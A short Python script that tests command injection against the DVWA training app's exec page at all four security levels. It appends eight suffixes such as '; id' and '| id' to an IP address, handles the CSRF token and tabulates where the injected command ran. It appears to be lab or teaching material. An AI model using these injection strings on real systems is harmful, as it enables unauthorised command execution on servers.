# Sends eight ways to add a second command to all four levels, and shows where "id" really ran.
from concurrent.futures import ThreadPoolExecutor
from dvwa import LEVELS, Session

PAGE = "/vulnerabilities/exec/"
TAILS = ["; id", " && id", " & id", " | id", " |id", " |- id", " &;& id", "\nid"]
RED, PLAIN = "\033[31m", "\033[0m"


def level(name):
    me, results = Session(name), []
    for tail in TAILS:
        me.get(PAGE)                                              # the last level wants a fresh token
        _, text = me.post(PAGE, ip="127.0.0.1" + tail, Submit="Submit", user_token=me.token)
        results.append("ran" if "uid=" in text else "refused" if "invalid IP" in text else "-")
    return results


with ThreadPoolExecutor(4) as pool:
    columns = list(pool.map(level, LEVELS))
print(f"{'after 127.0.0.1':18}" + "".join(f"{name:10}" for name in LEVELS))
for tail, *row in zip(TAILS, *columns):
    cells = "".join(f"{RED if cell == 'ran' else ''}{cell:10}{PLAIN}" for cell in row)
    print(f"{tail.strip(' ').replace(chr(10), '(line break) '):18}" + cells)
